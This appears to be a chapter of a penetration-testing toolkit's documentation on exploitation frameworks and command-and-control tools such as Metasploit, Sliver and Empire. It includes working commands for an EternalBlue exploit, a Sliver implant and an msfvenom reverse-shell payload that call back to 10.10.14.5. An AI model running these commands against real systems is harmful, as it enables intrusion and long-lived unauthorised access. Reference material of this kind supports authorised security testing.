# 15. Exploitation Frameworks & C2

Frameworks bundle exploits + payloads + post-exploitation; C2 frameworks manage implants across compromised hosts.
Installed by `install.sh` category `frameworks` (+ `payloads` for msfvenom).

## Core tools

### Metasploit Framework `[CORE]`
The exploitation framework: 2000+ exploits, payload generation, post-exploitation modules, pivoting, sessions.

```bash
msfconsole
msf6 > search eternalblue
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > set RHOSTS 10.0.0.5
msf6 > exploit
# sessions / shells:  msf6 > sessions -i 1   →   shell → python3 -c 'import pty; pty.spawn("/bin/bash")'
```
*Install:* apt `metasploit-framework` (Kali) or official omnibus installer.

### searchsploit `[CORE]`
Offline search of the Exploit-DB archive — find public exploits for whatever Nmap/version scanning revealed.

```bash
searchsploit apache 2.4
searchsploit -x 42315            # examine exploit text
searchsploit -m 42315            # copy to cwd
```
*Install:* apt `exploitdb` or git clone of `offensive-security/exploitdb`.

### msfvenom `[CORE]`
Payload generation for every architecture and format (see docs/16).

### Empire + Starkiller `[CORE]`
PowerShell/Python agent C2 with a modern GUI (Starkiller). Listeners, stagers, rich module library.

```bash
cd ~/pentest-tools/empire && ./ps-empire server        # start server
./Starkiller.AppImage                                  # GUI client
```
*Install:* Empire clone + Starkiller AppImage.

### Sliver `[CORE]`
Open-source Go C2 — the community's Cobalt Strike alternative. mTLS/HTTP/DNS implants, multi-player mode, implants cross-compile to any OS.

```bash
sliver-server
sliver > generate --mtls 10.10.14.5 --os linux --format executable
sliver > mtls --lhost 10.10.14.5
sliver > sessions → use <id> → shell / execute-assembly
```
*Install:* official installer script.

## Situational / niche

| Tool | Purpose | Notes |
|---|---|---|
| **Havoc** | Modern open-source C2 with GUI | clone + client binary |
| **Mythic** | Multi-agent, multi-platform C2 | docker-compose stack |
| **Covenant** | .NET C2 framework | .NET build |
| **PoshC2** | Python/PowerShell C2 | clone |
| **Merlin** | Go C2 over HTTP/2 | clone |
| **Villain** | Windows/Linux C2 over HTTPS | clone |
| **Koadic** | Windows post-exploitation RAT (JScript) | clone |
| **Nishang** | PowerShell offensive toolkit | scripts for every phase |
| **RouterSploit** | Router/embedded device exploits | clone: `rsf.py` |
| **ISF** | ICS/SCADA exploits | industrial systems |
| **Cobalt Strike** (commercial) | The red-team gold standard | licensed |

## Framework vs C2 — when to use what

- **Metasploit**: getting the initial foothold, known-CVE exploitation, quick shells.
- **C2 (Sliver/Empire/Havoc)**: managing long-lived access, moving laterally, staying organized across multiple hosts and operators.

```bash
# classic combo: exploit with MSF, hand off to C2
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=443 -f exe > msf.exe
# ... or stageless Sliver implant for opsec
```
